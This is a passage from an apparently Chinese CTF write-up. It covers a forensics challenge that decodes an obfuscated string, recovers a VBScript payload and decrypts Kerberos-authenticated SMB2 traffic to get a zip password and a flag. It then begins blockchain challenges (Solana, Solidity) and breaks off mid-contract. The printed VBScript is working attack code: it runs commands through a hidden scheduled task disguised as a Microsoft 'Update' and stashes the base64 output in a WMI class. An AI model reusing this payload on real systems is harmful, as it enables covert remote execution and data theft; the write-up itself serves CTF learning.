670329/6039*9095-8992*-9313+9418*6820-6710*62305/733*409055/3557*-2098+2199*1064988/9342*88288/2759*63440/1040*1250-1218*-9873+9942*-652+761*-5660+5772*242788/2093*1198263/9903*-408+418*-7386+7418*-3696+3728*48128/1504*7884-7852*1803-1734*5080-4970*7638-7538*3077-3045*283094/3878*728280/7140*50300/5030*-2815+2847*180064/5627*-5130+5162*-6798+6830*9189-9122*378882/3906*2639-2531*-9021+9129*315104/9847*449046/3939*491730/4430*5694-5583*-8637+8753*3918-3848*-387+498*-1255+1363*207100/2071*572670/5670*422256/3704*-5788+5834*-3692+3774*-9760+9861*455775/4425*-936+1041*2827-2712*1158492/9987*-5881+5982*872100/7650*489720/5830*-8256+8353*-7937+8052*1237-1130*-8648+8716*858904/8504*7201-7099*-293+398*935440/8504*6073-5968*-3797+3913*4467-4362*-3388+3499*5024-4914*-6729+6769*-9341+9375*2228-2131*-5420+5470*-1261+1312*-6946+7043*-6887+6985*1001011/9911*1224-1175*7252-7152*375705/8349*4177-4129*-8385+8485*-1403+1453*7390-7290*7539-7494*424424/8162*-6199+6251*-8339+8441*-5416+5466*1907-1862*5011-4954*2512-2413*9902-9851*513456/9008*1117-1072*-2692+2749*5125-5072*4600-4546*393210/3855*109197/1103*100929/1979*-4936+4990*290-188*6914-6813*-8116+8217*7285-7186*6452-6402*-886+920*166364/3781*110752/3461*-8891+9007*5265-5168*8076-7961*-747+854*-3937+4005*157156/1556*-8256+8358*654-549*394020/3582*9070-8965*-3053+3169*138600/1320*482628/4348*364320/3312*-8839+8883*-2896+2928*9354-9300*3604-3560*49824/1557*393908/5183*8045-7934*2454-2351*2597-2492*-9361+9471*461210/5426*-889+1004*9254-9153*9887-9773*336644/7651*-5656+5688*269456/6124*-6069+6101*246279/4829*4139-4098*51070/5107*289792/9056*-132+164*-4378+4410*173376/5418*-4847+4914*794042/8186*-5396+5504*309744/2868*288224/9007*1080150/9475*1033521/9311*3539-3428*-4341+4457*290-220*408480/3680*362880/3360*8012-7912*4442-4341*7156-7042*-9891+9937*72896/1072*3146-3045*736668/6821*983235/9735*321320/2770*-8039+8140*3969-3885*6835-6738*2685-2570*-9056+9163*133280/3332*5856-5822*-4168+4265*-3236+3286*400707/7857*-5721+5818*618380/6310*195839/1939*233583/4767*-4598+4698*509-464*9515-9467*638200/6382*416300/8326*-5132+5232*329580/7324*377-325*-1698+1750*265302/2601*-290+340*-1305+1350*499662/8766*6878-6779*414324/8124*294747/5171*3325-3280*3352-3295*140238/2646*9513-9459*4618-4516*853776/8624*6703-6652*6202-6148*-8556+8658*4434-4333*514696/5096*170577/1723*496500/9930*49776/1464*-4722+4766*47712/994*219719/5359*-5115+5125*47265/685*6353-6243*817800/8178*4160/130*125487/1719*198492/1946*-138+148*-9383+9393*4793-4723*-6384+6501*-7963+8073*-6762+6861*344056/2966*2021-1916*-4759+4870*7704-7594*-5404+5436*5678-5608*7087-6982*5444-5336*-2544+2645*12972/188*-955+1075*1024-919*8960-8845*-2458+2574*1985-1870*37440/936*-8450+8520*8947-8842*888732/8229*-7524+7625*6987-6907*481702/4966*6337-6221*2236-2132*-8374+8415*69320/6932*-2172+2204*-4726+4758*229-197*-2886+2918*717618/8646*949198/9398*1000732/8627*5913-5881*6554-6452*5915-5800*9267-9156*243008/7594*165249/2709*2605-2573*644674/9622*-885+999*4274-4173*1248-1151*259028/2233*-5476+5577*200186/2534*7793-7695*-7714+7820*740532/7332*-7278+7377*925796/7981*1159-1119*10033-9999*6224-6141*9621-9522*450642/3953*8192-8087*-8921+9033*521420/4495*7623-7518*-2036+2146*-4546+4649*318458/6923*79730/1139*-6110+6215*928584/8598*-9465+9566*9725-9642*8518-8397*-1160+1275*1132624/9764*183214/1814*813794/7466*8552-8473*-9108+9206*363262/3427*667307/6607*-3707+3806*-1349+1465*-8877+8911*-5013+5054*43980/4398*2815-2783*287872/8996*-5118+5150*2900-2868*330690/4530*4101-3999*8410-8378*9079-8977*40135/349*322011/2901*142278/3093*35840/512*240975/2295*2231-2123*-9625+9726*990-921*-1205+1325*-8166+8271*759690/6606*-2983+3099*4905-4790*-5144+5184*2138-2068*842520/8024*-4879+4987*-7629+7730*732160/9152*418361/4313*-7083+7199*-1622+1726*-3140+3181*5287-5255*423192/5038*2693-2589*7775-7674*-9463+9573*-4825+4835*8414-8382*75744/2367*-3210+3242*1415-1383*1663-1631*124992/3906*28064/877*5894-5862*7044-6974*313215/2983*-7973+8081*3910-3809*638802/9258*-149+269*3992-3887*7541-7426*-3852+3968*-1490+1605*-9728+9789*617874/9222*460614/6979*2276-2165*-8568+8679*-5547+5655*464-424*45668/932*218530/5330*3870-3860*-4096+4128*5254-5222*-1251+1283*5905-5873*8680-8611*-4402+4510*534405/4647*868701/8601*6340-6330*180544/5642*268928/8404*-8639+8671*-5555+5587*4679-4647*-5562+5594*-9818+9850*2392-2360*-1593+1663*-3623+3728*-8445+8553*2882-2781*-7971+8040*-7938+8058*700980/6676*6820-6705*7664-7548*-3447+3562*-8225+8286*4172-4105*2257-2191*6147-6036*-4613+4724*3329-3221*3339-3299*-4288+4336*163221/3981*71550/7155*24800/775*9106-9074*6782-6750*7541-7509*37605/545*-4454+4564*350300/3503*4873-4841*-4547+4620*-474+576*50080/5008*-9463+9532*589050/5355*836400/8364*-9477+9509*521640/7452*4038-3921*-6194+6304*-5880+5979*-7578+7694*275730/2626*555111/5001*266200/2420*8644-8634*-3230+3240*2703-2633*-574+691*-9437+9547*141867/1433*530816/4576*397845/3789*527-416*-4522+4632*1418-1386*5297-5231*-8654+8751*153870/1338*428846/4246*-5328+5382*29276/563*7649-7566*8675-8559*-5607+5721*-2138+2243*219670/1997*8484-8381*-6437+6505*718817/7117*-1577+1676*235320/2120*808800/8088*132815/1315*1262-1222*4779-4713*5922-5801*85312/992*117370/1210*-1795+1903*298464/9327*4310-4192*1141-1074*7526-7415*1010-910*5269-5168*6696-6655*27420/2742*-777+809*-4466+4498*2877-2845*-1456+1488*259375/3125*940007/9307*3238-3122*2852-2820*-2483+2594*1865-1777*8048-7971*-2357+2433*7364-7332*89243/1463*-5186+5218*490239/7317*-6630+6744*4712-4611*-776+873*2210-2094*2893-2792*-5334+5413*860538/8781*-6558+6664*8807-8706*-1247+1346*8066-7950*282560/7064*273190/8035*-2616+2693*229-114*-5323+5443*-8080+8189*5231-5123*-8547+8597*2649-2603*173-105*625-546*238084/3092*906-838*2753-2642*-9182+9281*-9142+9259*233151/2139*2175-2074*9029-8919*9474-9358*68952/2028*267853/6533*-1654+1664*-172+204*4096/128*-7865+7897*7122-7090*-857+940*193516/1916*781376/6736*5572-5540*2535-2424*-8422+8500*5811-5700*228300/2283*-9792+9893*1001-969*-6878+6939*1136-1104*9129-9018*9343-9255*-6423+6500*-7534+7610*228252/4962*-4776+4843*-7727+7841*988992/9792*-5700+5797*895288/7718*-3096+3197*363-294*-5638+5746*6254-6153*2115-2006*862-761*867570/7887*5246-5130*378360/9459*4262-4228*-8385+8483*-6387+6484*5049-4934*-4869+4970*7533-7479*-3053+3105*307224/9036*-9130+9171*-2323+2333*-6705+6737*205216/6413*158624/4957*2832-2800*-3236+3347*-163+241*-5647+5758*4925-4825*8214-8113*-8224+8270*5232-5132*502654/5182*1756-1640*-1290+1387*-4644+4728*5697-5576*470288/4199*-4948+5049*9938-9906*-5157+5218*6709-6677*67864/1996*5789-5691*-9149+9254*9448-9338*6745-6699*83692/854*1683-1586*9524-9409*784871/7771*2747-2693*-6153+6205*-5494+5528*-7376+7386*-7341+7373*-6073+6105*-4692+4724*219328/6854*-1897+2008*328614/4213*-330+441*-6925+7025*4903-4802*-7302+7348*815016/7026*1824-1723*1857-1737*9237-9121*25280/790*7090-7029*-2864+2896*-8746+8864*482-415*3100-2989*-1371+1471*692456/6856*4419-4409*-6149+6181*143872/4496*-5587+5619*2570-2538*-8229+8312*95243/943*-3472+3588*84352/2636*-2793+2859*729645/6949*171050/1555*-1502+1599*8675-8561*109626/906*1786-1703*-2023+2139*794124/6966*349864/3464*-2105+2202*970318/8902*297632/9301*371795/6095*-1885+1917*-1347+1414*-2855+2969*-4017+4118*86039/887*9929-9813*4253-4152*3677-3598*7870-7772*344076/3246*-7407+7508*841104/8496*8524-8408*3732-3692*290904/8556*-4248+4313*300900/4425*-4639+4718*9874-9806*9602-9536*-5545+5591*15604/188*395-279*4885-4771*713464/7064*-9811+9908*654872/6008*5466-5432*7804-7763*18580/1858*5158-5126*370-338*1251-1219*-4436+4468*-9121+9187*5721-5616*-6633+6743*-9562+9659*1068750/9375*-2324+2445*385784/4648*1036-920*671118/5887*-2876+2977*-2305+2402*406788/3732*2151-2105*9603-9519*-6412+6533*-7256+7368*1366-1265*-5777+5809*575413/9433*162112/5066*86730/1770*726-716*2085-2053*-5509+5541*281696/8803*151008/4719*2847-2781*540015/5143*10061-9951*918493/9469*815100/7150*60863/503*2401-2318*712356/6141*-4053+4167*403394/3994*-3576+3673*5104-4995*4160-4114*6998-6919*7209-7097*392991/3891*9058-8948*8086-8076*7299-7267*-7880+7912*3253-3221*1921-1889*386100/5850*3268-3163*-1853+1963*4123-4026*709992/6228*1313-1192*-7443+7526*2988-2872*-819+933*-861+962*3285-3188*-7459+7568*6288-6242*-9565+9652*-8511+8625*337050/3210*-170+286*7075-6974*-7917+7949*4611-4500*555048/7116*576756/5196*695300/6953*9061-8960*-4410+4456*19140/174*-484+595*-5660+5760*-5441+5542*-4893+4977*12342/102*9213-9101*5301-5200*357-257*813130/9455*3494-3397*-4573+4681*-1709+1826*1776-1675*7619-7609*7989-7957*147488/4609*151936/4748*5737-5705*228558/3463*-5515+5620*-7324+7434*-4624+4721*-6835+6949*809369/6689*1164-1081*5876-5760*9939-9825*-8045+8146*6570-6473*-1414+1523*180734/3929*8768-8688*673-562*455745/3963*431655/4111*800864/6904*3646-3541*-7605+7716*538670/4897*3746-3714*61183/1003*-4834+4866*28368/591*-1402+1412*158656/4958*6357-6325*-8733+8765*2106-2074*580668/8798*223335/2127*-7120+7230*824-727*563958/4947*6098-5977*-1198+1281*381756/3291*6797-6683*8148-8047*9185-9088*-4378+4487*5525-5479*339612/4043*-8023+8144*1435-1323*458540/4540*-539+571*6850-6789*5321-5289*276650/5533*-1811+1821*-7722+7754*-4440+4472*214-182*29824/932*231504/5936*-3888+3920*2023-1958*-2528+2636*484488/4486*118336/3698*-2593+2663*594738/5358*36822/323*-9773+9882*935468/9644*9407-9291*66592/2081*5903-5842*475912/7676*264928/8279*8275-8243*231309/1977*205436/1771*-3987+4089*392-347*450016/9184*4908-4854*1356-1248*102515/1015*36000/1125*2187-2142*152448/4764*-4482+4599*1586-1470*4939-4837*9372-9327*-3990+4046*247776/7743*-2757+2802*5824/182*-9456+9573*732656/6316*-6192+6294*-4624+4669*319284/6516*283230/5245*-4311+4419*-7364+7465*1327-1317*309152/9661*9723-9691*-6194+6226*4093-4061*6062-5996*1937-1832*981-871*-9410+9507*-7615+7729*6199-6078*-1433+1516*-6084+6200*-8523+8637*730331/7231*821687/8471*-2265+2374*2286-2240*8930-8863*-4048+4152*9711-9614*1243-1129*221361/2667*-2865+2966*758176/6536*7216-7184*366610/6010*8588-8556*169082/4973*-7442+7559*4160-4044*-1229+1331*7713-7668*466-410*-5244+5278*4159-4149*7479-7447*105952/3311*3504-3472*123232/3851*3735-3669*9520-9423*-9402+9517*242804/2404*7530-7476*3186-3134*8814-8731*1398-1282*5631-5517*418425/3985*5571-5461*9708-9605*-7509+7577*430967/4267*3179-3080*1485-1374*-3082+3182*714777/7077*2580-2548*234057/3837*114688/3584*310992/4712*-4749+4854*-3606+3716*405460/4180*63954/561*6878-6757*6688-6605*523276/4511*632244/5546*-4487+4588*9291-9194*8676-8567*-7882+7928*6127-6045*3572-3471*-1455+1552*8803-8703*11676/139*3189-3088*455520/3796*8275-8159*7488-7478*1638-1606*2982-2950*-77+109*6788-6756*427035/5145*100091/991*609812/5257*-2596+2628*17226/261*1700-1595*467280/4248*705384/7272*6508-6394*8751-8630*2746-2663*5403-5287*6219-6105*74235/735*1123-1026*-7196+7305*22080/690*121268/1988*-854+886*-2508+2586*409368/3688*285360/2460*-2667+2771*-4863+4968*742280/6748*7915-7812*55170/5517*216512/6766*-4190+4222*-394+426*248704/7772*-3551+3634*-1838+1939*544-428*82880/2590*-4743+4854*500370/6415*-3757+3868*1165-1065*724877/7177*4916-4884*6864-6803*1632-1600*-2924+3002*328449/2959*-7324+7440*3892-3788*520800/4960*227-117*-848+951*71210/7121*1775-1706*559680/5088*-1128+1228*3551-3519*505400/7220*611676/5228*-3066+3176*3364-3265*8531-8415*-2188+2293*990342/8922*622380/5658*-8410+8420
"

# 分割符号，先进行计算，再转换为字符

delimiter
 
=
 
chr
(
int
(
412650
 
/
 
9825
))
 
# 强制转换为整数

# 使用 Python 的 split 方法来模拟 VBScript 的 Split

tgCkvHzLfnluUjonbpHlONFeuZDEhZM
 
=
 
DgtsBdJtEpjIlKMcvpKuMkflhSPGhjk
.
split
(
delimiter
)

PFdUCUBuebAkdpolqLKtaWRPdRgMinr
 
=
 
""

# 遍历数组并拼接字符串

for
 
ovAMSOWhTVsIBXdbZCDgELLDJUWTVRN
 
in
 
tgCkvHzLfnluUjonbpHlONFeuZDEhZM
:

 
PFdUCUBuebAkdpolqLKtaWRPdRgMinr
 
=
 
PFdUCUBuebAkdpolqLKtaWRPdRgMinr
 
+
 
chr
(
int
(
eval
(
ovAMSOWhTVsIBXdbZCDgELLDJUWTVRN
)))

# 输出最终结果

print
(
PFdUCUBuebAkdpolqLKtaWRPdRgMinr
)
```

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65

66

67

68

69

70

71

72

73

74

75

76

77

78

79

80

81

82

83

84

85

86

87

88

89

90

91

92

93
```

| Dim command command = Base64StringDecode("QzpcV2luZG93c1w3ei5leGUgeCAtcG9PQ0RMYmtaOU10dTY3QWx5aDh1QWFGSHk2S0RzQ2JHIC15IEM6XFdpbmRvd3NcZmxhZy56aXA=") If FileExists("C:\Windows\Temp\windows-object-8e6e9f8c-20ff-4f7b-91a6-30ba2fa08e1a.log") Then inputFile = "C:\Windows\Temp\windows-object-8e6e9f8c-20ff-4f7b-91a6-30ba2fa08e1a.log" Set inStream = CreateObject("ADODB.Stream") inStream.Open inStream.type= 1 'TypeBinary inStream.LoadFromFile(inputFile) readBytes = inStream.Read() Set oXML = CreateObject("Msxml2.DOMDocument") Set oNode = oXML.CreateElement("base64") oNode.dataType = "bin.base64" oNode.nodeTypedValue = readBytes Base64Encode = oNode.text On Error Resume Next Set objTestNewInst = GetObject("Winmgmts:root\Cimv2:Win32_OSRecoveryConfigurationDataBackup.CreationClassName=""dbb76404-b72e-42fa-aa16-8a92bc066e11""") If Err.Number <> 0 Then Err.Clear wbemCimtypeString = 8 Set objClass = GetObject("Winmgmts:root\cimv2:Win32_OSRecoveryConfigurationDataBackup") Set objInstance = objClass.spawninstance_ objInstance.CreationClassName = "dbb76404-b72e-42fa-aa16-8a92bc066e11" objInstance.DebugOptions = Base64Encode objInstance.put_ Else End If Else Const TriggerTypeDaily = 1 Const ActionTypeExec = 0 Set service = CreateObject("Schedule.Service") Call service.Connect Dim rootFolder Set rootFolder = service.GetFolder("\") Dim taskDefinition Set taskDefinition = service.NewTask(0) Dim regInfo Set regInfo = taskDefinition.RegistrationInfo regInfo.Description = "Update" regInfo.Author = "Microsoft" Dim settings Set settings = taskDefinition.settings settings.Enabled = True settings.StartWhenAvailable = True settings.Hidden = False settings.DisallowStartIfOnBatteries = False Dim triggers Set triggers = taskDefinition.triggers Dim trigger Set trigger = triggers.Create(7) Dim Action Set Action = taskDefinition.Actions.Create(ActionTypeExec) Action.Path = "c:\windows\system32\cmd.exe" Action.arguments = "/Q /c " & command & " 1> C:\Windows\Temp\windows-object-8e6e9f8c-20ff-4f7b-91a6-30ba2fa08e1a.log 2>&1" Dim objNet, LoginUser Set objNet = CreateObject("WScript.Network") LoginUser = objNet.UserName If UCase(LoginUser) = "SYSTEM" Then Else LoginUser = Empty End If Call rootFolder.RegisterTaskDefinition("a2609d3c-2173-43a4-8e9a-1e9fa02eb00a", taskDefinition, 6, LoginUser, , 3) Call rootFolder.DeleteTask("a2609d3c-2173-43a4-8e9a-1e9fa02eb00a",0) End If Function FileExists(FilePath) Set fso = CreateObject("Scripting.FileSystemObject") If fso.FileExists(FilePath) Then FileExists=CBool(1) Else FileExists=CBool(0) End If End Function Function Base64StringDecode(ByVal vCode) Set oXML = CreateObject("Msxml2.DOMDocument") Set oNode = oXML.CreateElement("base64") oNode.dataType = "bin.base64" oNode.text = vCode Set BinaryStream = CreateObject("ADODB.Stream") BinaryStream.Type = 1 BinaryStream.Open BinaryStream.Write oNode.nodeTypedValue BinaryStream.Position = 0 BinaryStream.Type = 2 ' All Format => utf-16le - utf-8 - utf-16le BinaryStream.CharSet = "utf-8" Base64StringDecode = BinaryStream.ReadText Set BinaryStream = Nothing Set oNode = Nothing End Function |

```
Dim command

command = Base64StringDecode("QzpcV2luZG93c1w3ei5leGUgeCAtcG9PQ0RMYmtaOU10dTY3QWx5aDh1QWFGSHk2S0RzQ2JHIC15IEM6XFdpbmRvd3NcZmxhZy56aXA=")

If FileExists("C:\Windows\Temp\windows-object-8e6e9f8c-20ff-4f7b-91a6-30ba2fa08e1a.log") Then

 inputFile = "C:\Windows\Temp\windows-object-8e6e9f8c-20ff-4f7b-91a6-30ba2fa08e1a.log"

 Set inStream = CreateObject("ADODB.Stream")

 inStream.Open

 inStream.type= 1 'TypeBinary

 inStream.LoadFromFile(inputFile)

 readBytes = inStream.Read()

 Set oXML = CreateObject("Msxml2.DOMDocument")

 Set oNode = oXML.CreateElement("base64")

 oNode.dataType = "bin.base64"

 oNode.nodeTypedValue = readBytes

 Base64Encode = oNode.text

 On Error Resume Next

 Set objTestNewInst = GetObject("Winmgmts:root\Cimv2:Win32_OSRecoveryConfigurationDataBackup.CreationClassName=""dbb76404-b72e-42fa-aa16-8a92bc066e11""")

 If Err.Number <> 0 Then

 Err.Clear

 wbemCimtypeString = 8

 Set objClass = GetObject("Winmgmts:root\cimv2:Win32_OSRecoveryConfigurationDataBackup")

 Set objInstance = objClass.spawninstance_

 objInstance.CreationClassName = "dbb76404-b72e-42fa-aa16-8a92bc066e11"

 objInstance.DebugOptions = Base64Encode

 objInstance.put_

 Else

 End If

Else

 Const TriggerTypeDaily = 1

 Const ActionTypeExec = 0

 Set service = CreateObject("Schedule.Service")

 Call service.Connect

 Dim rootFolder

 Set rootFolder = service.GetFolder("\")

 Dim taskDefinition

 Set taskDefinition = service.NewTask(0)

 Dim regInfo

 Set regInfo = taskDefinition.RegistrationInfo

 regInfo.Description = "Update"

 regInfo.Author = "Microsoft"

 Dim settings

 Set settings = taskDefinition.settings

 settings.Enabled = True

 settings.StartWhenAvailable = True

 settings.Hidden = False

 settings.DisallowStartIfOnBatteries = False

 Dim triggers

 Set triggers = taskDefinition.triggers

 Dim trigger

 Set trigger = triggers.Create(7)

 Dim Action

 Set Action = taskDefinition.Actions.Create(ActionTypeExec)

 Action.Path = "c:\windows\system32\cmd.exe"

 Action.arguments = "/Q /c " & command & " 1> C:\Windows\Temp\windows-object-8e6e9f8c-20ff-4f7b-91a6-30ba2fa08e1a.log 2>&1"

 Dim objNet, LoginUser

 Set objNet = CreateObject("WScript.Network")

 LoginUser = objNet.UserName

 If UCase(LoginUser) = "SYSTEM" Then

 Else

 LoginUser = Empty

 End If

 Call rootFolder.RegisterTaskDefinition("a2609d3c-2173-43a4-8e9a-1e9fa02eb00a", taskDefinition, 6, LoginUser, , 3)

 Call rootFolder.DeleteTask("a2609d3c-2173-43a4-8e9a-1e9fa02eb00a",0)

End If

Function FileExists(FilePath)

 Set fso = CreateObject("Scripting.FileSystemObject")

 If fso.FileExists(FilePath) Then

 FileExists=CBool(1)

 Else

 FileExists=CBool(0)

 End If

End Function

Function Base64StringDecode(ByVal vCode)

 Set oXML = CreateObject("Msxml2.DOMDocument")

 Set oNode = oXML.CreateElement("base64")

 oNode.dataType = "bin.base64"

 oNode.text = vCode

 Set BinaryStream = CreateObject("ADODB.Stream")

 BinaryStream.Type = 1

 BinaryStream.Open

 BinaryStream.Write oNode.nodeTypedValue

 BinaryStream.Position = 0

 BinaryStream.Type = 2

 ' All Format => utf-16le - utf-8 - utf-16le

 BinaryStream.CharSet = "utf-8"

 Base64StringDecode = BinaryStream.ReadText

 Set BinaryStream = Nothing

 Set oNode = Nothing

End Function
```

上面的命令解 base64 之后可以得到,那看来我们得找到压缩包,发现还有 SMB2 的流量还没解

| 1 |

```
1
```

| C: \W indows \7 z.exe x -poOCDLbkZ9Mtu67Alyh8uAaFHy6KDsCbG -y C: \W indows \f lag.zip |

```
C:
\W
indows
\7
z.exe x -poOCDLbkZ9Mtu67Alyh8uAaFHy6KDsCbG -y C:
\W
indows
\f
lag.zip
```

在这里因为使用 Kerberos 认证的 SMB2 ,使用 Administrator 的 keytab 解密后可以在 TGS-REP 中拿到对应的 sessionKey ,然后去找对应的 sessionid

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38
```

| └─$ tshark -r SU_AD-new.pcapng -T fields -e smb2.sesid -Y "smb2.session_flags" 0x0000140010000005 0x0000140010000001 0x0000140010000009 0x000014001000000d 0x0000140010000021 └─$ tshark -r SU_AD-new.pcapng -T fields -e kerberos.keyvalue -Y "kerberos.tgs_rep_element" c475652caee0502bbf57d0583c8d02f7 9ea564454a9c0b1f68d152cb72e49baa 2251c04efe1ea59d1d1871ef65ae1ce5 400ececb0dfa0b9e69debe0cd859b7b4 057ca236576c77a46c3974840f1a407f 33ae4d4ec622a59a608be73401e0ed07 e51d8cb6c90edf710dc40abd1674b4a8 2f01979ce80d1b0468e13913783a93d8 1c913ffb20ee24ebf9931219abc42733 623d72da227e21d121a717cdca99acab 9bf31c984e0b6eceef03f62b2e1fc4c7 bbd726262d77b70910a682b46057fcab c21a6dcad2a1f7727066812921bf7663 21c35302d8b8c8f768a6f484f14147e2 9b6986ac10cecc53b8e0844d38966636 6a135b71f157559a01df18a4504bd57e 17d800c1bee4da83b9d100b874c34157 ae9223ea37198a6db27a190c0743fe98 c56da4c1123eac7befe2859e19551977 686a413dfd7287c7256d28fc9ae42763 db8e1919de3bbcefbb3c499e6e677fef 2caa4b21a66a5655bbf9d4034d140bbd 1ae1c6bc7a46fac766d8d01037374204 a7bb0b1deac713c8880819f6f6669656 87a0017feb2b6d2967a59e27fa787ae8 fd2cef8022df97883ef5d0c190767263 9711c2f1d3333fa1a4e56e4a75a399f9 85b000e1a7537c9cf2697742ca0a4575 c9d11a65cd42431068238b4f13c2e891 1e889304545619c60f517e056bc1829c |

```
└─$ tshark -r SU_AD-new.pcapng -T fields -e smb2.sesid -Y 
"smb2.session_flags"
 0x0000140010000005

0x0000140010000001

0x0000140010000009

0x000014001000000d

0x0000140010000021

└─$ tshark -r SU_AD-new.pcapng -T fields -e kerberos.keyvalue -Y 
"kerberos.tgs_rep_element"

c475652caee0502bbf57d0583c8d02f7

9ea564454a9c0b1f68d152cb72e49baa

2251c04efe1ea59d1d1871ef65ae1ce5

400ececb0dfa0b9e69debe0cd859b7b4

057ca236576c77a46c3974840f1a407f

33ae4d4ec622a59a608be73401e0ed07

e51d8cb6c90edf710dc40abd1674b4a8

2f01979ce80d1b0468e13913783a93d8

1c913ffb20ee24ebf9931219abc42733

623d72da227e21d121a717cdca99acab

9bf31c984e0b6eceef03f62b2e1fc4c7

bbd726262d77b70910a682b46057fcab

c21a6dcad2a1f7727066812921bf7663

21c35302d8b8c8f768a6f484f14147e2

9b6986ac10cecc53b8e0844d38966636

6a135b71f157559a01df18a4504bd57e

17d800c1bee4da83b9d100b874c34157

ae9223ea37198a6db27a190c0743fe98

c56da4c1123eac7befe2859e19551977

686a413dfd7287c7256d28fc9ae42763

db8e1919de3bbcefbb3c499e6e677fef

2caa4b21a66a5655bbf9d4034d140bbd

1ae1c6bc7a46fac766d8d01037374204

a7bb0b1deac713c8880819f6f6669656

87a0017feb2b6d2967a59e27fa787ae8

fd2cef8022df97883ef5d0c190767263

9711c2f1d3333fa1a4e56e4a75a399f9

85b000e1a7537c9cf2697742ca0a4575

c9d11a65cd42431068238b4f13c2e891

1e889304545619c60f517e056bc1829c
```

提取的 keyvalue 直接前 5 个和 sessionid 对应就好,然后 smb2 的 sessionid 默认以小端序存储(低位字节存储在前,高位字节存储在后)在解密的时候得恢复成大端序

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21
```

| def reverse_session_id ( session_id ): # 去掉 0x 前缀 session_id = session_id . replace ( "0x" , "" ) # 按字节分组并反转 reversed_id = "" . join ([ session_id [ i : i + 2 ] for i in range ( 0 , len ( session_id ), 2 )][:: - 1 ]) return reversed_id # 处理多个 Session ID 的函数 def process_multiple_session_ids ( session_ids ): # 分割多个 ID session_id_list = session_ids . split ( "," ) # 对每个 ID 反转 reversed_ids = [ reverse_session_id ( session_id ) for session_id in session_id_list ] return reversed_ids session_ids = "0x0000140010000005,0x0000140010000001,0x0000140010000009,0x000014001000000d,0x0000140010000021" reversed_session_ids = process_multiple_session_ids ( session_ids ) print ( reversed_session_ids ) [ '0500001000140000' , '0100001000140000' , '0900001000140000' , '0d00001000140000' , '2100001000140000' ] |

```
def
 
reverse_session_id
(
session_id
):

 
# 去掉 0x 前缀

 
session_id
 
=
 
session_id
.
replace
(
"0x"
,
 
""
)

 
# 按字节分组并反转

 
reversed_id
 
=
 
""
.
join
([
session_id
[
i
:
i
+
2
]
 
for
 
i
 
in
 
range
(
0
,
 
len
(
session_id
),
 
2
)][::
-
1
])

 
return
 
reversed_id

# 处理多个 Session ID 的函数

def
 
process_multiple_session_ids
(
session_ids
):

 
# 分割多个 ID

 
session_id_list
 
=
 
session_ids
.
split
(
","
)

 
# 对每个 ID 反转

 
reversed_ids
 
=
 
[
reverse_session_id
(
session_id
)
 
for
 
session_id
 
in
 
session_id_list
]

 
return
 
reversed_ids

session_ids
 
=
 
"0x0000140010000005,0x0000140010000001,0x0000140010000009,0x000014001000000d,0x0000140010000021"

reversed_session_ids
 
=
 
process_multiple_session_ids
(
session_ids
)

print
(
reversed_session_ids
)

[
'0500001000140000'
,
 
'0100001000140000'
,
 
'0900001000140000'
,
 
'0d00001000140000'
,
 
'2100001000140000'
]
```

拿密码 oOCDLbkZ9Mtu67Alyh8uAaFHy6KDsCbG 去解密得到 flag
flag{Sk_l!kEs_aD_BuT_Ad_i5_7Oo_Hard_T_T}

## BLOCKCHAIN

### Onchain Checkin

solana 的环境看到给了一个 Program ID 为 SUCTF2Q25DnchainCheckin11111111111111111111 ,那就直接去搜索( Anchor.toml 里面也写了 cluster 为 devnet )

https://explorer.solana.com/address/SUCTF2Q25DnchainCheckin11111111111111111111?cluster=devnet

在 Checkin 结构体的 checkin 方法中，代码中有:

| 1 |

```
1
```

| msg! ( "flag1" ); |

```
msg!
(
"flag1"
);
```

那就直接看运行的日志的output就行,发现flag1和flag2都在日志了

| 1 |

```
1
```

| self . checkin_state . flag3 = self . account3 . key (); |

```
self
.
checkin_state
.
flag3
 
=
 
self
.
account3
.
key
();
```

这里的 flag3 是 account3 的公钥

### Onchain Magician

出题人 wp: https://www.seaeye.cn/archives/518.html

首先先拿到源码分析一下

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46
```

| // SPDX-License-Identifier: UNLICENSED pragma solidity 0 . 8 . 28 ; contract MagicBox { struct Signature { uint8 v ; bytes32 r ; bytes32 s ; } address magician ; bytes32 alreadyUsedSignatureHash ; bool isOpened ; constructor () {} function isSolved () public view returns ( bool ) { return isOpened ; } function getMessageHash ( address _magician ) public view returns ( bytes32 ) { return keccak256 ( abi . encodePacked ( "I want to open the magic box" , _magician , address ( this ), block . chainid )); } function _getSignerAndSignatureHash ( Signature memory _signature ) internal view returns ( address , bytes32 ) { address signer = ecrecover ( getMessageHash ( msg . sender ), _signature . v , _signature . r , _signature . s ); bytes32 signatureHash = keccak256 ( abi . encodePacked ( _signature . v , _signature . r , _signature . s )); return ( signer , signatureHash ); } function signIn ( Signature memory signature ) external { require ( magician == address ( 0 ), "Magician already signed in" ); ( address signer , bytes32 signatureHash ) = _getSignerAndSignatureHash ( signature ); require ( signer == msg . sender , "Invalid signature" ); magician = signer ; alreadyUsedSignatureHash = signatureHash ; } function openBox ( Signature memory signature ) external { require ( magician == msg . sender , "Only magician can open the 